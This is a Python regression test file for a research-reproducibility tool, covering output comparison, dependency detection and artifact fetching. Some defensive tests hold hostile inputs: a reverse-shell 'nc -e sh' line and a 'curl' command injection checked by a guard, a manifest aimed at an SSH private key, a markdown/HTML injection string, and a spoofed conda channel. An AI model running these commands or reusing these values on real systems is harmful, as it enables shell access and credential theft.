"""Regressions for the defects found in the review of December 2026."""

from __future__ import annotations

import io

import pytest

from reprobe import compare
from reprobe.llm import guard, roles
from reprobe.report import markdown


def _compare(tmp_path, name, committed: bytes, regenerated: bytes):
    pytest.importorskip("pandas")
    for side, data in (("src", committed), ("run", regenerated)):
        (tmp_path / side).mkdir(exist_ok=True)
        (tmp_path / side / name).write_bytes(data)
    return compare.compare_outputs(tmp_path / "src", tmp_path / "run", [name])[0]


@pytest.mark.parametrize("name,a,b", [
    ("r.tsv", b"n\n2000\t1\n2001\t2\n", b"n\n1990\t1\n1991\t2\n"),
    ("r.csv", b"n\n2000,1\n2001,2\n", b"n\n1990,1\n1991,2\n"),
])
def test_changed_consecutive_row_labels_are_a_difference(tmp_path, name, a, b):
    """pandas turns labels 2000, 2001 into a RangeIndex, which was read as "no labels"."""
    assert _compare(tmp_path, name, a, b)["status"] == "differs"


def test_both_parquet_columns_of_one_name_are_compared(tmp_path):
    pa = pytest.importorskip("pyarrow")
    import pyarrow.parquet as pq

    def data(first):
        buf = io.BytesIO()
        pq.write_table(pa.table([first, [3, 4]], names=["x", "x"]), buf)
        return buf.getvalue()
    assert _compare(tmp_path, "d.parquet", data([1, 2]), data([99, 98]))["status"] == "differs"


def test_lines_within_tolerance_are_not_counted_as_differing(tmp_path):
    r = _compare(tmp_path, "log.txt", b"loss 0.123456789012\nacc 0.98\nstatus ok\n",
                 b"loss 0.123456789013\nacc  0.98\nstatus failed\n")
    assert r["status"] == "differs" and "1 of 3 lines" in r["detail"] and "line 3" in r["detail"]


def test_untrusted_values_cannot_add_markdown_structure():
    assert "\n" not in markdown._ml("fine\n\n## Verdict\n**runs**")
    assert markdown._code("a`<img src=x>`.py") == "``a`<img src=x>`.py``"
    assert markdown._code("plain.py") == "`plain.py`"
    assert markdown._md_cell("1 | 1\n2") == "1 &#124; 1 2"


@pytest.mark.parametrize("text,clean", [("Acme Inc revenue", True), ("eye_sync analysis.py", True),
                                        ("nc -e sh host 1", False), ("x; curl http://h", False)])
def test_the_guard_matches_whole_command_names(text, clean):
    assert guard.is_clean({"path": text}) is clean


@pytest.mark.parametrize("value,produced,found", [
    ("1,234", "n = 1234", True), ("1234", "n = 1,234", True), ("\u22120.53", "r = -0.53", True),
    ("0.5-0.7", "low 0.5 high 0.7", True), ("0.53", "r = -0.53", False), ("1,234", "1 and 234", False),
])
def test_numbers_are_matched_as_papers_print_them(value, produced, found):
    assert roles._value_in_output(value, produced) is found


def test_detect_refuses_a_local_path_an_author_manifest_names(tmp_path, monkeypatch):
    """`run` refused it, `detect` copied the directory into its work tree."""
    from typer.testing import CliRunner

    from reprobe import cli
    secret, art = tmp_path / "secret", tmp_path / "art"
    secret.mkdir()
    art.mkdir()
    (secret / "id_rsa").write_text("k", encoding="utf-8")
    (art / "a.py").write_text("print(1)", encoding="utf-8")
    (art / "autoui-repro.yml").write_text(
        f"version: 1\nrun:\n  steps: [a.py]\ndata_sources:\n  - source: {secret.as_posix()}\n    into: stolen\n",
        encoding="utf-8")
    work = tmp_path / "work"
    out = CliRunner().invoke(cli.app, ["detect", str(art), "--workroot", str(work), "--no-llm"])
    assert "data source failed" in out.output
    assert not list(work.rglob("id_rsa"))


def test_the_logged_command_is_not_output(tmp_path):
    from reprobe.runners import base, rmarkdown
    log = tmp_path / "run.log"
    log.write_text(f"$ docker run img Rscript -e '{rmarkdown._RENDER}'\n\n", encoding="utf-8")
    assert base._tail(str(log)) == ""
    assert not rmarkdown._said(str(log), rmarkdown._NO_LATEX)
    with log.open("a", encoding="utf-8") as fh:
        fh.write(rmarkdown._NO_LATEX + "\nrendering\n")
    assert rmarkdown._said(str(log), rmarkdown._NO_LATEX)
    assert base._tail(str(log)).endswith("rendering")


def test_a_short_failing_log_is_not_an_oom(tmp_path):
    """The OOM watch's own script is in the logged command."""
    from reprobe import docker_exec
    log = tmp_path / "run.log"
    log.write_text("$ docker run img " + " ".join(docker_exec._watched(["bash", "-c", "x"])) + "\n\nno\n",
                   encoding="utf-8")
    assert docker_exec.OOM_MARK not in docker_exec._log_tail_text(log, 512).splitlines()


def test_a_config_directory_without_limits_is_an_error(tmp_path):
    from reprobe.config import load_config
    with pytest.raises(FileNotFoundError, match="limits.yaml"):
        load_config(tmp_path)


def test_a_data_cell_keeps_its_line_break_between_two_deposits(tmp_path):
    from reprobe.cli import _read_refs
    p = tmp_path / "s.csv"
    p.write_text('# season\nurl,data\n\nhttps://github.com/a/b,"https://osf.io/abcde\n'
                 'https://zenodo.org/records/1"\n# "off\nhttps://github.com/c/d,\n', encoding="utf-8")
    refs = _read_refs(str(p))
    assert refs[0]["data"] == ["https://osf.io/abcde", "https://zenodo.org/records/1"]
    assert refs[1]["url"] == "https://github.com/c/d"


def test_markup_in_a_step_path_is_printed_literally(tmp_path, capsys):
    from reprobe import cli
    from reprobe.models import Report, RunResult
    rep = Report(submission_id="s", harness_version="r", timestamp="",
                 steps=[RunResult(runner="python", target="x[/b].py", status="pass")])
    cli._print_report_summary(rep, tmp_path)
    assert "x[/b].py" in capsys.readouterr().out


def test_windows_separators_in_a_manifest_step_become_posix(tmp_path):
    from reprobe.detect import detect
    (tmp_path / "scripts").mkdir()
    (tmp_path / "scripts" / "a.py").write_text("print(1)", encoding="utf-8")
    (tmp_path / "autoui-repro.yml").write_text("version: 1\nrun:\n  steps: ['scripts\\a.py']\n", encoding="utf-8")
    assert [s.target for s in detect(tmp_path)[0].steps] == ["scripts/a.py"]


# ---------------------------------------------------------------- detection
def _pkgs(tmp_path, code: str) -> list[str]:
    from reprobe.detect.signatures import scan_py_packages
    p = tmp_path / "m.py"
    p.write_text(code, encoding="utf-8")
    return scan_py_packages(tmp_path, [p])


def test_files_with_a_byte_order_mark_keep_their_first_line(tmp_path):
    from reprobe.detect.signatures import scan_py_packages
    from reprobe.envbuild.sanitize import filter_requirements
    req = tmp_path / "requirements.txt"
    for enc in ("utf-8-sig", "utf-16"):
        req.write_text("numpy==1.26.4\r\npandas\r\n", encoding=enc)
        assert filter_requirements(req, tmp_path) == (["numpy==1.26.4", "pandas"], [])
    (tmp_path / "main.py").write_text("import shap\n", encoding="utf-8-sig")
    assert scan_py_packages(tmp_path, [tmp_path / "main.py"]) == ["shap"]


def test_imports_map_to_the_distribution_that_provides_them(tmp_path):
    assert _pkgs(tmp_path, "import docx, pptx, grpc, whisper, faiss, psycopg2, win32com.client\n") == [
        "faiss-cpu", "grpcio", "openai-whisper", "psycopg2-binary", "python-docx", "python-pptx", "pywin32"]
    assert _pkgs(tmp_path, "from google.colab import drive\nfrom google import genai\n"
                           "from google.cloud import storage\n") == ["google-cloud-storage", "google-genai"]


def test_no_import_maps_to_a_name_pypi_does_not_have():
    from reprobe.detect import _pipreqs_mapping as m
    from reprobe.detect.signatures import _pipreqs_mapping
    assert m.NOT_ON_PYPI and not m.NOT_ON_PYPI & set(_pipreqs_mapping().values())


def test_modules_that_left_the_standard_library_are_not_packages(tmp_path):
    assert _pkgs(tmp_path, "import distutils.util, imp, cgi, numpy\n") == ["numpy"]


def test_imports_inside_blocks_are_still_found(tmp_path):
    code = ("def f():\n  with open('x') as g:\n    for i in g:\n      import a1\n"
            "class C:\n  if 1:\n    pass\n  else:\n    import a2\n"
            "match 1:\n  case 1:\n    import a3\nasync def h():\n  while 1:\n    import a4\n")
    assert _pkgs(tmp_path, code) == ["a1", "a2", "a3", "a4"]


def test_setup_py_is_not_an_analysis_step(tmp_path):
    from reprobe.detect import detect
    (tmp_path / "setup.py").write_text("from setuptools import setup\nsetup()\n", encoding="utf-8")
    (tmp_path / "experiment.py").write_text("print(1)\n", encoding="utf-8")
    assert [s.target for s in detect(tmp_path)[0].steps] == ["experiment.py"]


def test_a_readme_names_whole_file_names(tmp_path):
    from reprobe.detect import detect
    for n in ("data.py", "load_data.py"):
        (tmp_path / n).write_text("print(1)\n", encoding="utf-8")
    (tmp_path / "README.md").write_text("Run load_data.py, then data.py.\n", encoding="utf-8")
    assert [s.target for s in detect(tmp_path)[0].steps] == ["load_data.py", "data.py"]


@pytest.mark.parametrize("name", ["codecheck.yml", "autoui-repro.yml"])
@pytest.mark.parametrize("text", ["date: 2023-02-30\n", "a: " + "[" * 3000 + "\n"])
def test_bad_yaml_values_do_not_crash_detection(tmp_path, name, text):
    from reprobe.detect import detect
    (tmp_path / name).write_text(text, encoding="utf-8")
    (tmp_path / "a.py").write_text("print(1)\n", encoding="utf-8")
    assert detect(tmp_path)[0].artifact_types


def test_a_conda_spec_cannot_name_a_channel_with_one_colon():
    from reprobe.envbuild.sanitize import sanitize_conda_env
    spec = {"dependencies": ["evil-user:x:numpy", "conda-forge::x:numpy", "conda-forge::numpy", "scipy=1.11"]}
    clean, dropped = sanitize_conda_env(spec)
    assert clean["dependencies"] == ["conda-forge::numpy", "scipy=1.11"] and len(dropped) == 2


# ---------------------------------------------------------------- fetching
def _repo(path):
    from reprobe.fetch.base import run_git
    path.mkdir()

    def git(*a):
        r = run_git(["-c", "user.name=t", "-c", "user.email=t@example.org", *a], cwd=path)
        assert r.returncode == 0, r.stderr
        return r.stdout.strip()
    git("init", "-q", "-b", "main")
    (path / "release").mkdir()
    (path / "release" / "x").write_text("1", encoding="utf-8")
    git("add", ".")
    git("commit", "-qm", "a")
    git("update-ref", "refs/remotes/origin/main", "HEAD")
    git("commit", "-q", "--allow-empty", "-m", "b")
    git("update-ref", "refs/remotes/origin/release/v1", "HEAD")
    want = git("rev-parse", "HEAD")
    git("reset", "-q", "--hard", "HEAD~1")
    return want


def test_a_branch_name_with_a_slash_is_resolved(tmp_path):
    """`git checkout release` restored the folder `release/` and exited 0."""
    from reprobe.fetch import git_host as gh
    want = _repo(tmp_path / "r")
    cands = gh._browser_ref_candidates("https://github.com/o/r/tree/release/v1/sub/a.py")
    assert cands[-1] == "release"
    assert gh._resolve_commit(tmp_path / "r", cands) == ("release/v1", want)
    assert gh._resolve_commit(tmp_path / "r", ["release"]) is None


@pytest.mark.parametrize("url,want,one_file", [
    ("https://github.com/o/r/releases/download/v1.0/d.zip", ["v1.0"], True),
    ("https://github.com/o/r/archive/refs/tags/v1.0.zip", ["v1.0"], True),
    ("https://gitlab.com/g/r/-/archive/v2/r-v2.tar.gz", ["v2"], True),
    ("https://github.com/o/r/raw/main/x.csv", ["main/x.csv", "main"], True),
    ("https://github.com/o/r/tree/main", ["main"], False),
    ("https://github.com/o/r", [], False),
])
def test_refs_in_git_host_urls(url, want, one_file):
    from reprobe.fetch import git_host as gh
    assert gh._browser_ref_candidates(url) == want
    assert gh.names_one_file(url) is one_file


def test_parallel_downloads_keep_order_and_never_share_a_path(tmp_path):
    import threading
    import time

    from reprobe.fetch.base import download_all, new_checksum_stats
    active, peak, lock = set(), [0], threading.Lock()

    def fake(url, dest, **kw):
        with lock:
            assert dest not in active
            active.add(dest)
            peak[0] = max(peak[0], len(active))
        time.sleep(0.02)
        with lock:
            active.discard(dest)
        return url != "u3", "note " + url
    jobs = [(f"n{i}", f"u{i}", tmp_path / ("same" if i in (1, 2) else f"f{i}"), {}) for i in range(8)]
    stats, warnings = new_checksum_stats(), []
    assert download_all(fake, jobs, stats, warnings) == ["note u3"]
    assert warnings == ["n3: note u3"] and stats["failed"] == 1 and stats["not_provided"] == 7
    assert 1 < peak[0] <= 4


def test_dns_pins_of_two_threads_do_not_mix():
    import socket
    from concurrent.futures import ThreadPoolExecutor
    from threading import Barrier

    from reprobe.fetch import base
    real, both = socket.getaddrinfo, Barrier(2)

    def ask(n):
        with base._pinned_dns("h.example", [n]):
            both.wait(5)
            got = socket.getaddrinfo("h.example", 443)
            both.wait(5)
        return got
    with ThreadPoolExecutor(2) as pool:
        assert list(pool.map(ask, [1, 2])) == [[1], [2]]
    assert socket.getaddrinfo is real


def test_osf_components_are_fetched_and_named(tmp_path, monkeypatch):
    from reprobe.fetch import osf

    class R:
        ok = True

        def __init__(self, body):
            self.body = body

        def raise_for_status(self):
            pass

        def json(self):
            return self.body

    def get(url, **kw):
        if "/children/" in url:
            kids = [{"id": "child", "attributes": {"title": "Data: raw/1"}}] if "/abcde/" in url else []
            return R({"data": kids})
        if url.endswith("/files/osfstorage/"):
            node = url.split("/")[-4]
            return R({"data": [{"attributes": {"kind": "file", "name": f"{node}.txt"},
                                "links": {"download": f"https://x/{node}"}}]})
        return R({"data": {"type": "nodes"} if "/guids/" in url else []})
    monkeypatch.setattr(osf, "get", get)
    monkeypatch.setattr(osf, "download", lambda url, dest, **k: (True, "ok"))
    jobs = []
    monkeypatch.setattr(osf, "download_all", lambda d, j, s, w: jobs.extend(j) or [])
    r = osf.OSFFetcher().fetch("https://osf.io/abcde", tmp_path)
    assert [j[2].relative_to(tmp_path).as_posix() for j in jobs] == ["abcde.txt", "Data_ raw_1/child.txt"]
    assert any("1 OSF component" in w for w in r.warnings)


def test_a_zenodo_record_without_files_is_no_archival_pin(tmp_path, monkeypatch):
    from types import SimpleNamespace

    from reprobe.fetch import data_source, zenodo
    body = {"doi": "10.1136/x", "files": [], "metadata": {"access_right": "restricted"}}
    monkeypatch.setattr(zenodo, "get", lambda *a, **k: SimpleNamespace(
        raise_for_status=lambda: None, json=lambda: body))
    r = zenodo.ZenodoFetcher().fetch("https://zenodo.org/records/7", tmp_path)
    assert r.pin.kind == "none" and any("restricted" in w for w in r.warnings)
    monkeypatch.setattr(data_source, "get", lambda *a, **k: SimpleNamespace(status_code=410))
    assert data_source._probe_zenodo("7")["status"] == "not-found"


def test_a_figure_is_not_taken_for_the_paper(tmp_path):
    from reprobe.paper import find_pdf
    (tmp_path / "plots").mkdir()
    (tmp_path / "plots" / "main_effect_trust.pdf").write_bytes(b"%PDF")
    (tmp_path / "3613904.3641909.pdf").write_bytes(b"%PDF" + b"0" * 900)
    assert find_pdf(tmp_path).name == "3613904.3641909.pdf"


def test_a_tar_with_colons_in_names_extracts(tmp_path):
    import tarfile

    from reprobe.fetch import base
    from reprobe.fetch.software_heritage import _bundle_root
    swhid = "swh:1:dir:" + "a" * 40
    with tarfile.open(tmp_path / "b.tar.gz", "w:gz") as t:
        info = tarfile.TarInfo(f"{swhid}/a.py")
        info.size = 1
        t.addfile(info, io.BytesIO(b"1"))
    warnings = []
    base.maybe_unzip(tmp_path, warnings)
    assert not warnings
    assert (_bundle_root(tmp_path, swhid) / "a.py").read_bytes() == b"1"
